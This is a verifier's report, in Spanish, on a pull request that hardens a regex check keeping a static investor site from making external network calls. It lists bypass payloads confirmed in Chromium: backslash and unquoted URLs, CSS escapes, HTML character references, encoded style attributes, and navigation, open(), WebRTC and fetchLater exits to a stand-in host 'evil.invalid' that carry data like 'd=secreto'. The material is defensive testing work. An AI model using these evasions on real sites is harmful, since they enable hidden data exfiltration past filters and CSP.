# Verificador 11 de PR-0013

**Fecha:** 2026-12-04
**Rama:** `feat/sprint-04-outbox-sync`, HEAD 3d11fde (`test(inv01): corrige V10-0013-01 a -05 del chequeo de red del sitio`). Revisé `git show 3d11fde` completo y la historia del chequeo (`git log -p -- tests/invariants/test_inv01_no_actuation.py`).
**Rol:** verificador independiente. No escribí el código ni encontré los hallazgos. No toqué código de producción ni tests existentes. No hice commits.
**Tests nuevos:** `tests/adversarial/test_verif11_0013.py` (sin commit): 9 pasan y 38 son `xfail(strict=True)`, cada uno con su propio decorador (`pytest.param(..., marks=xfail)`). Con `--runxfail` los 38 fallan en la aserción del defecto (`assert _flags(...)` da `False`; en -07, `assert actual.get(...) == directive`) y no antes.

## Resumen

| Hallazgo | Veredicto |
|---|---|
| V10-0013-01 | **VERIFICADO.** `//*.evil…` y `//<TAB>evil…` se marcan. Un barrido de 3 360 combinaciones no da ninguna URL válida que 4ac004a (= 7281428^) marcara y HEAD no |
| V10-0013-02 | **NO VERIFICADO.** Los 10 casos de V10 se marcan. Pero la corrección introduce una regresión frente a 6d02b5a: un atributo sin comillas (V11-0013-01). Además, la clase sigue abierta fuera de un atributo con comillas (V11-0013-02) |
| V10-0013-03 | **NO VERIFICADO.** Los 7 casos de V10 se marcan. Pero no se aplicó la corrección propuesta: la excepción `url:` sigue siendo global. Se agregaron 7 formas más a la lista negativa, y hay al menos 10 que siguen sin verse (V11-0013-05) |
| V10-0013-04 | **NO VERIFICADO.** Los 2 casos se marcan. La regla solo cubre `\2f`, `\3a` y seis referencias de `/` y `:` con `;`. Chromium carga 8 formas de escape CSS (V11-0013-02) y 5 referencias HTML (V11-0013-03) que no se marcan |
| V10-0013-05 | **VERIFICADO** para la clase reportada (borrar *otra* etiqueta). Los 2 casos y la variante `{i <a && <img …>}` se marcan. Queda un resto de la clase hermana V9-0013-02: un `style` del mismo `<a>` escrito con referencias de carácter se borra (V11-0013-04) |

Hallazgos nuevos:

| ID | Severidad | Veredicto | Resumen |
|---|---|---|---|
| V11-0013-01 | Media | CONFIRMADO | Regresión de 3d11fde frente a 6d02b5a: `<img src=\\host>` y `<img src=/\host>` (sin comillas) ya no se marcan |
| V11-0013-02 | Baja | CONFIRMADO | La clase de V10-02/-04 sigue abierta fuera de un atributo con comillas: escapes y continuación de CSS, objeto `style` de JSX, `imagesrcset` |
| V11-0013-03 | Baja | CONFIRMADO | Referencias de carácter HTML sin `;`, de otra letra o `&Tab;` |
| V11-0013-04 | Baja | CONFIRMADO | La excepción de `<a href>` borra un `style` del mismo `<a>` escrito con referencias de carácter |
| V11-0013-05 | Baja | CONFIRMADO | Con `url:` global, 10 formas de cargar la variable siguen sin marcarse |
| V11-0013-06 | Baja | CONFIRMADO (WebRTC: PLAUSIBLE) | Navegar con `open()` global o con `.click()`, WebRTC y `fetchLater` no se marcan. La CSP no frena la navegación |
| V11-0013-07 | Baja | CONFIRMADO | `PR-0013.md` cita mal la CSP (`script-src 'self'`; la real lleva `'unsafe-inline'`), dice que bloquea "cualquier carga externa" (la navegación no) y ningún test fija las directivas en que se apoya |

Ninguno toca el camino del vehículo ni abre un camino a actuadores. El sitio real actual cumple: `test_static_site_makes_no_network_calls` pasa.

## Comandos ejecutados y resultados reales

Antes de cada `uv run` ejecuté `export UV_SYSTEM_CERTS=1; unset UV_NATIVE_TLS`.

| Comando | Resultado |
|---|---|
| `uv run pytest tests/adversarial/test_verif10_0013.py tests/adversarial/test_verif9_0013.py tests/invariants/test_inv01_no_actuation.py -q -p no:randomly -rxXf` | 139 passed. Los 23 casos de V10 pasan sin `xfail` |
| `git show 3d11fde -- tests \| grep -cE '^-.*assert'` | `0`. En `test_verif10_0013.py` solo se quitaron los 5 decoradores `xfail`, sin tocar parámetros ni aserciones. En `test_inv01_no_actuation.py` no se quitó ninguna aserción |
| Arnés en el scratchpad: extrae `NETWORK_CALL` y `ALLOWED_SITE_LOADS` de 4ac004a (= 7281428^), 7281428, 6d02b5a y 3d11fde con `git show <c>:tests/invariants/test_inv01_no_actuation.py` y aplica cada versión, línea a línea, a 37 casos | Los 37 dan `False` en HEAD. `<img src=\\evil.invalid/p.gif>` y `<img src=/\evil.invalid/p.gif>` dan `True` en 6d02b5a y `False` en 3d11fde. Los demás dan `False` en las 4 versiones |
| Barrido de regresión: 8 prefijos × 7 comillas × 4 esquemas × 6 separadores × 10 continuaciones (3 360 líneas), comparando 4ac004a con HEAD | 56 líneas marcadas antes y no ahora. Todas son `// evil…`, `//\x0bevil…`, `//\x0cevil…` o `//` a fin de línea. `new URL(u, "https://site.invalid/x")` de Node 22 da `ERR_INVALID_URL` en las 4 formas (el espacio y los controles C0 son prohibidos en el host). `\x0b` y `\x0c` además parten la línea en `splitlines()`. Ninguna es una carga |
| Chromium 1243 (Playwright de `apps/investor-site/node_modules`, `/opt/pw-browsers`), **sin CSP**: cada fragmento servido con `route.fulfill` desde `https://site.test/`, registrando toda petición a otro origen | Las 19 formas de V11-01 a -04 que son HTML o CSS piden `https://evil.invalid/…`: A1 a A8, C1 a C3, D1 a D5, E1, E2 y F11 (detalle abajo) |
| Chromium 1243 **con la CSP de `vercel.json`** (leída del archivo) como cabecera | Bloquea: el fondo CSS con `\/` (A1), `<img src=\\…>` (C1), el `style` codificado de `<a>` (E1) y un `<script>` creado con `Object.assign` (F2). **No bloquea**: `a.click()` sobre `<a href="https://evil.invalid/g2?d=secreto">` (navega), `open("https://evil.invalid/g3?d=1")` y `<meta http-equiv="refresh">` |
| `uv run pytest tests/adversarial/test_verif11_0013.py -q -p no:randomly` | 9 passed, 38 xfailed |
| `uv run pytest tests/adversarial/test_verif11_0013.py -q -p no:randomly --runxfail` | 38 failed, 9 passed. 37 fallos son `assert False` en `assert _flags(...)`. El de -07 es `assert "script-src 'self' 'unsafe-inline'" == "script-src 'self'"` |
| `uv run ruff check` y `uv run ruff format --check` en `test_verif11_0013.py` | All checks passed. 1 file already formatted |
| `uv run pytest tests/integration tests/e2e tests/invariants tests/adversarial tests/security -q -p no:randomly` (3 corridas) | 1.ª con mi archivo: 679 passed, 1 failed, 57 xfailed. Falló `test_verif_0011.py::test_verif_0011_58_memory_is_flat_once_the_bounded_caches_are_warm`. 2.ª sin mi archivo (`--ignore`): 671 passed, 19 xfailed. 3.ª con mi archivo: **680 passed, 57 xfailed, 0 failed**. Ese test, solo, pasa (1 passed en 44 s). Ver I2 |
| `uv run pytest tests/unit tests/spec --cov --cov-branch --cov-report=term-missing:skip-covered --cov-fail-under=100 -p no:randomly -q` | 4458 passed, 1 skipped. "Required test coverage of 100% reached. Total coverage: 100.00%" |

No corrí mutmut ni las pruebas de carga: 3d11fde solo toca tests y documentación.

## Verificación por hallazgo

### V10-0013-01: VERIFICADO

- `//[^ /\n]` reemplaza a `//[^\s/*]`. Los dos casos de V10 se marcan sin `xfail` y sin cambios en sus aserciones.
- Busqué regresiones frente a 4ac004a (el chequeo anterior a 7281428) con el barrido de 3 360 líneas.
  - Las 56 diferencias son `//` seguido de espacio, `\x0b`, `\x0c` o fin de línea.
  - Node las rechaza (`ERR_INVALID_URL`), así que no son cargas.
  - La URL partida justo después de `//` sí se ve donde puede ser válida:
    - en un atributo con comillas, por la regla de valor abierto;
    - en CSS, porque la continuación necesita `\` y `//\` se marca.
  - Ambos casos están en los tests que pasan.

### V10-0013-02: NO VERIFICADO

- Los 10 casos de V10 se marcan: `(?i:\bhttps?:)`, la regla de dos barras con espacios en medio, la de valor abierto a fin de línea y la lista blanca de cadena literal para un valor calculado.
- **Regresión (V11-0013-01).** 6d02b5a marcaba la barra invertida al inicio del valor con la comilla opcional (`[\"'`]?\s*[/\\]\\`). 3d11fde exige la comilla (`\{?\s*[\"'`]`). En `.astro` el HTML admite atributos sin comillas, y Chromium carga `<img src=\\evil.invalid/c1.gif>` y `<img src=/\evil.invalid/c2.gif>`.
- **La clase sigue abierta (V11-0013-02).** Todas las reglas nuevas viven dentro de `src|href|…\s*=\s*\{?\s*["'`]`. Una URL en CSS o en un objeto `style` de JSX no pasa por un atributo así. Es el mismo defecto (cerrar los ejemplos y no la clase) que V10 señaló en V9-0013-03.

### V10-0013-03: NO VERIFICADO

- Los 7 casos de V10 se marcan.
- La corrección que propusieron V9 y V10, limitar `url:` a `src/data/costs.ts`, no se aplicó. `ALLOWED_SITE_LOADS` sigue con `\burl:\s*([\"'])https://[^\"'\s]*\2`, que vale en cualquier archivo.
- La lista negativa creció en 7 formas y siguen 10 sin verse (V11-0013-05). Es una lista abierta: cada API de DOM o JSX que acepta una URL es otra entrada.

### V10-0013-04: NO VERIFICADO

- Se marcan `\2f`, `\3a` y `&#47;`, `&#58;`, `&#x2f;`, `&#x3a;`, `&sol;` y `&colon;`, siempre con `;`.
- En CSS, `\` seguido de un carácter que no es hexadecimal es ese mismo carácter: `\/`, `\:` y `\t` (= `t`). Además `\68 ` es `h`, `\9 ` es un tabulador y `\` + salto de línea es una continuación. Chromium cargó las 8 formas (V11-0013-02).
- En HTML, una referencia numérica sin `;` se decodifica igual, y hay referencias para cualquier letra del esquema (`&#104;` = `h`) y para el tabulador (`&Tab;`, `&#9;`). Chromium cargó las 5 (V11-0013-03).
- V10 lo dejó PLAUSIBLE. Ahora queda confirmado en un navegador.

### V10-0013-05: VERIFICADO (con un resto, V11-0013-04)

- La excepción es ahora `<a(?:\s+[\w-]+(?:\s*=\s*"[^"<>{}:/\\()]*")?)*?\s+href…`. Pide espacio tras `<a`, nombres de atributo y valores entre comillas dobles sin `<>{}:/\()`.
- Los dos casos de V10 se marcan, y también `{i <a && <img src={s.url} data-href="https://…" />}`. `data-href` ya no basta: el `href` tiene que ir precedido de espacio.
- Lo borrado solo puede contener atributos del propio `<a>` con valores sin esos caracteres, así que no se borra otra etiqueta.
- Resto (V11-0013-04): las referencias de carácter de un valor de atributo se decodifican. Un `style` del mismo `<a>` puede escribir `:`, `(` y `/` como `&#58;`, `&#40;` y `&#47;` (o `&colon;`, `&lpar;`, `&sol;`). Se borra entero junto con el `href`, y la regla de entidades de `NETWORK_CALL` ya no lo ve. Es la clase de V9-0013-02 que V10 dio por verificada.

## Hallazgos nuevos

### V11-0013-01: regresión de 3d11fde, atributo sin comillas con barra invertida

- **Severidad:** Media. Es la regresión de un test de invariante, con el mismo criterio que V9-0013-01 y V10-0013-01. No afecta al vehículo y el sitio actual cumple.
- **Enfoque:** tests que no verifican lo que prometen (regresión).
- **Veredicto:** CONFIRMADO.
- **Ubicación:** `tests/invariants/test_inv01_no_actuation.py`, `NETWORK_CALL`, regla `(?i:(?<![\w-])(?:src|…)\s*=\s*\{?\s*[\"'`][^\"'`]*?[/\\]\s*[/\\])`. La comilla dejó de ser opcional.
- **Reproducción:** `test_v11_0013_01_unquoted_backslash_urls_seen_by_6d02b5a_are_still_seen`, 2 casos, `xfail(strict=True)` cada uno. Con `--runxfail` fallan en `assert _flags(line)`. Con la versión de 6d02b5a, en el arnés, dan `True`:
  1. `<img src=\\evil.invalid/p.gif>`: Chromium pide `https://evil.invalid/c1.gif`.
  2. `<img src=/\evil.invalid/p.gif>`: Chromium pide `https://evil.invalid/c2.gif`.
- **Corrección propuesta:** volver a hacer opcional la comilla en esa regla, como en 6d02b5a. Y, como piden V9 y V10, normalizar el texto antes de buscar en vez de seguir enumerando formas.

### V11-0013-02: la clase de V10-0013-02/-04 fuera de un atributo con comillas

- **Severidad:** Baja.
- **Enfoque:** tests que no verifican lo que prometen.
- **Veredicto:** CONFIRMADO. Chromium cargó `evil.invalid` en cada caso HTML o CSS.
- **Ubicación:** `NETWORK_CALL`. Las reglas de barras, de valor abierto y de escapes solo cubren el valor entre comillas de un atributo de la lista, y `\2f`/`\3a`.
- **Reproducción:** `test_v11_0013_02_urls_outside_a_quoted_attribute_are_seen`, 14 casos con un `xfail(strict=True)` cada uno. Con `--runxfail` los 14 fallan en `assert _flags(text)`.
  - CSS (`.x { background: … }`):
    1. `url("/\/evil…")`
    2. `url(/\/evil…)`
    3. `url(http\:evil…)`
    4. `url(h\ttp:evil…)`
    5. `url("\68 ttp:evil…")`
    6. `url("/\` + salto de línea + `/evil…")`
    7. `url("/<TAB>/evil…")`
    8. `url("/\9 /evil…")`
  - Objeto `style` de JSX:
    9. `"url(/\t/evil…)"`
    10. `"url(/\\evil…)"`
    11. `"url(/" + "/evil…)"`
    12. una plantilla con salto de línea entre las barras
  - Otros:
    13. `<img src=\/\evil…>` (sin comillas; tampoco lo veía 6d02b5a)
    14. `<link rel="preload" as="image" imagesrcset="\\evil… 1x">`: `imagesrcset` no está en la lista y el lookbehind `(?<![\w-])srcset` lo excluye.
- **Impacto:** el chequeo promete ver toda carga externa y no ve las que el navegador arma después de decodificar CSS, JS o HTML.
- **Corrección propuesta:** la de V9 y V10. Revisar el `dist/` compilado con un parser HTML y CSS real (o, en el E2E, registrar toda petición a otro origen con Playwright; ver "Riesgos"). Como mínimo, decodificar los escapes CSS y JS y las referencias HTML del archivo entero y quitar `\t\r\n` antes de aplicar las reglas.

### V11-0013-03: referencias de carácter HTML no cubiertas

- **Severidad:** Baja.
- **Enfoque:** tests que no verifican lo que prometen.
- **Veredicto:** CONFIRMADO en Chromium (en `.astro`, que emite el atributo tal cual. No compilé JSX con entidades).
- **Ubicación:** `NETWORK_CALL`, alternativa `&#0*(?:47|58);|&#x0*(?:2f|3a);|&(?:sol|colon);`.
- **Reproducción:** `test_v11_0013_03_html_character_references_are_seen`, 5 casos con un `xfail(strict=True)` cada uno. Con `--runxfail` fallan en `assert _flags(line)`:
  1. `src="http&#58evil…"`: sin `;`.
  2. `src="&#104;ttp:evil…"`
  3. `src="/&Tab;/evil…"`
  4. `src="/&#9;/evil…"`
  5. `src="/&#47evil…"`: sin `;`.
- **Corrección propuesta:** marcar toda referencia `&#…` y `&[A-Za-z]+;?` en un archivo del sitio (hoy no hay ninguna; verificado: el test del sitio pasa), o decodificar con `html.unescape` antes de buscar.

### V11-0013-04: la excepción de `<a href>` borra un `style` codificado del mismo `<a>`

- **Severidad:** Baja.
- **Enfoque:** tests que no verifican lo que prometen.
- **Veredicto:** CONFIRMADO. Chromium pide `https://evil.invalid/e1.gif` y `…/e2.gif`.
- **Ubicación:** `ALLOWED_SITE_LOADS`, alternativa de `<a href>`. El conjunto `[^"<>{}:/\\()]` no excluye `&` ni `;`.
- **Reproducción:** `test_v11_0013_04_the_a_href_exception_does_not_erase_an_encoded_style`, 2 casos con un `xfail(strict=True)` cada uno. Con `--runxfail` fallan en `assert _flags(line)`:
  1. `<a style="background-image&#58;url&#40;https&#58;&#47;&#47;evil.invalid&#47;p.gif&#41;" href="https://ok.invalid/">x</a>`
  2. El mismo con `&colon;`, `&lpar;`, `&sol;` y `&rpar;`.
- **Corrección propuesta:** excluir también `&` en los valores admitidos entre `<a` y `href`, o, mejor, no admitir ningún atributo con valor antes del `href`: el sitio real solo usa `<a href=…>` y `<a class=… href=…>`.

### V11-0013-05: con `url:` global, la lista de formas de cargar una variable sigue abierta

- **Severidad:** Baja. Hoy los `url:` del sitio solo están en `src/data/costs.ts` y se usan en `<a href={s.url}>`.
- **Enfoque:** tests que no verifican lo que prometen.
- **Veredicto:** CONFIRMADO.
- **Ubicación:** `ALLOWED_SITE_LOADS`, `\burl:\s*([\"'])https://[^\"'\s]*\2`, sin cambios desde 7281428.
- **Reproducción:** `test_v11_0013_05_a_url_field_loaded_through_a_variable_is_seen`, 10 casos con un `xfail(strict=True)` cada uno. Cada caso es `const s = { url: "https://evil.invalid/x" };` (línea borrada) seguido de:
  1. `el.innerHTML = '<img src="' + s.url + '">';`
  2. `Object.assign(e, { src: s.url })` sobre un `<script>` creado
  3. `e["src"] = s.url;`
  4. `const p = { src: s.url };` y `<img {...p} />`
  5. `style={{ backgroundImage: "url(" + s.url + ")" }}`
  6. `el.style.backgroundImage = "url(" + s.url + ")";`
  7. `<image xlinkHref={s.url} />`
  8. `<feImage href={s.url} />`
  9. `<link rel="stylesheet"` + salto de línea + `type="text/css" href={s.url} />`
  10. `<link rel="preload" as="image" imageSrcSet={s.url} />`

  Con `--runxfail` los 10 fallan en `assert _flags(_DECL + load)`.
- **Corrección propuesta:** la que ya propusieron V9 y V10. Limitar la excepción `url:` a `apps/investor-site/src/data/costs.ts`. Así una URL absoluta en cualquier otro archivo se marca, la cargue quien la cargue, y la lista negativa deja de ser necesaria para este caso.

### V11-0013-06: salidas de red que no están en la lista y que la CSP no frena

- **Severidad:** Baja.
- **Enfoque:** rutas de salida no cubiertas.
- **Veredicto:**
  - Navegación: CONFIRMADO. Chromium con la CSP real navega a `https://evil.invalid/g2?d=secreto` por `a.click()` y a `…/g3?d=1` por `open()`.
  - WebRTC: PLAUSIBLE. CSP Level 3 no aplica `connect-src` a ICE/STUN; no observé el tráfico UDP.
  - `fetchLater`: CONFIRMADO solo en el chequeo (`\bfetch\b` no casa con `fetchLater`). No lo probé en el navegador.
- **Ubicación:** `NETWORK_CALL`, la lista de API (`window.open\(` exige `window.`) y la excepción de `<a href>`/`href={…}`.
- **Reproducción:** `test_v11_0013_06_other_network_exits_are_seen`, 4 casos con un `xfail(strict=True)` cada uno. Con `--runxfail` fallan en `assert _flags(text)`:
  1. `open(s.url);`
  2. `<a id="go" href={s.url}>` y `document.getElementById("go").click();`
  3. `new RTCPeerConnection({ iceServers: [{ urls: "stun:evil.invalid:3478" }] })`
  4. `fetchLater("/x")`
- **Impacto:** son las únicas formas que encontré de sacar datos del sitio publicado con la CSP actual.
- **Corrección propuesta:**
  - marcar `\bopen\s*\(` (salvo métodos con receptor, como `.open(`), `.click()` y `.dispatchEvent(` sobre enlaces, `RTCPeerConnection` y `fetchLater`;
  - considerar `navigate-to` (no lo implementa ningún navegador). El freno real es el E2E de "Riesgos".

### V11-0013-07: `PR-0013.md` cita mal la CSP y se apoya en directivas que ningún test fija

- **Severidad:** Baja. Contradicción entre documentación y configuración.
- **Enfoque:** contradicciones entre documentos.
- **Veredicto:** CONFIRMADO.
- **Ubicación:** `docs/revisiones/PR-0013.md:26`, agregado en 3d11fde: "la CSP de `vercel.json` (`connect-src 'self'`, `img-src 'self' data: blob:`, `script-src 'self'`) bloquea igual en el navegador cualquier carga externa que el chequeo estático no vea".
- **Reproducción:**
  1. `test_v11_0013_07_pr_0013_quotes_the_csp_of_vercel_json`, `xfail(strict=True)`. Con `--runxfail` falla en `assert "script-src 'self' 'unsafe-inline'" == "script-src 'self'"`. `vercel.json` lleva `script-src 'self' 'unsafe-inline'`.
  2. "Cualquier carga externa" es falso para la navegación: ver la tabla de comandos, `a.click()`, `open()` y `meta refresh` navegan con la CSP puesta.
  3. `grep -rn "connect-src\|img-src\|default-src" apps/investor-site/tests` no da nada. El único E2E de cabeceras (`tests/e2e/robustness.spec.ts`) solo exige `frame-ancestors 'none'` y que no haya violaciones. Ningún test fallaría si alguien aflojara `connect-src` o `img-src`, que son justo el respaldo que el documento invoca.
- **Corrección propuesta:**
  - citar la CSP literal y quitar "cualquier carga externa" (la navegación no la frena);
  - fijar en el E2E de cabeceras las directivas `default-src`, `connect-src`, `img-src`, `script-src`, `style-src`, `font-src`, `base-uri` y `form-action`.

## Observaciones (Info, sin test)

- **I1 (V11).** Falsos positivos de las reglas nuevas, todos en la dirección segura: `this.data = rows;`, `chart.background = color;`, un `href={…}` de un `<a>` partido en otra línea, la palabra `<base>` en prosa y `//TODO`. Cada uno haría fallar el test aunque no haya carga. Hoy el sitio no tiene ninguno.
- **I2 (V11).** `tests/adversarial/test_verif_0011.py::test_verif_0011_58_memory_is_flat_once_the_bounded_caches_are_warm` falló 1 de 3 corridas de la suite amplia y pasa solo. Es inestable y no depende de este commit: la corrida que falló y la que pasó tenían los mismos archivos.
- **I3 (V11).** La fila de V10-0013-02 en `PR-0013.md` describe la corrección como "en un atributo que carga se marcan dos barras seguidas…". Es exacto, pero no dice que dejó de marcar el atributo sin comillas (V11-0013-01).

## Lo que intenté y no encontró problema

- Falsos positivos sobre el sitio real: `test_static_site_makes_no_network_calls` pasa en HEAD.
- `<a href>` legítimos (`<a href>`, `<a class href>`, `<a class target href>`, `<a href={s.url}>`) siguen sin marcarse.
- `src={cond ? "/a.png" : "/\\evil"}` y toda expresión que no sea una única cadena literal se marcan.
- La excepción de `<a href>`:
  - borra `<a srcset="x" href="https://…">`, pero `srcset` no carga nada en un `<a>`;
  - no borra `<abbr title href="https://…">` ni `<a {...x} href="https://…">`, que se marcan (falso positivo en la dirección segura).
- Las fuentes de Google siguen permitidas solo con el host terminado en `.com`.
- Ningún test existente se debilitó en 3d11fde: 0 aserciones quitadas, solo se quitaron decoradores `xfail` de V10.
- Los 23 casos de V10 pasan sin `xfail` y sus aserciones no cambiaron.

## Lo que no pude revisar

- JSX compilado por TypeScript/Astro con entidades HTML (V11-0013-03 probado solo como HTML de `.astro`).
- El tráfico UDP de WebRTC bajo la CSP (V11-0013-06, WebRTC queda PLAUSIBLE).
- mutmut y carga: el commit no toca código de producción.

## Riesgo real para el sitio publicado

- **Con la CSP de `vercel.json`:** todas las cargas de subrecursos que el chequeo no ve las bloquea Chromium. Probé un fondo CSS, `<img>`, el `style` de `<a>` y un `<script>` dinámico: `img-src 'self' data: blob:`, `script-src 'self' 'unsafe-inline'` y `default-src 'self'` cubren el resto.
- **Lo que la CSP no frena:**
  - la navegación de nivel superior (`a.click()`, `open()`, `location`, `meta refresh`);
  - WebRTC (plausible).

  Como el sitio es estático, sin sesión ni datos de usuario, ese canal solo podría sacar lo que el propio código ya trae. El riesgo real es bajo.
- **Fuera de Vercel no hay CSP:** `astro preview`, otro hosting o una copia de `dist/`. En ese caso el chequeo estático es la única barrera, y tiene los huecos de V11-01 a -06.
- **Ninguno de estos riesgos alcanza al vehículo:** el sitio está fuera del camino del edge y no tiene rutas hacia actuadores.
- **Convergencia:** es la cuarta ronda (V8, V9, V10, V11) en que la lista de expresiones regulares línea a línea cierra los ejemplos y deja la clase, y esta vez además con una regresión. Una garantía que converge sería un E2E que cargue `dist/` en Playwright, interactúe como ya lo hacen los E2E y falle ante cualquier petición o navegación a un origen distinto de `localhost` salvo `fonts.googleapis.com` y `fonts.gstatic.com`. Junto con eso, fijar las directivas de la CSP (V11-0013-07).

## Archivos

- `tests/adversarial/test_verif11_0013.py` (nuevo, sin commit)
- `docs/revisiones/PR-0013/verificador-11.md` (este informe)
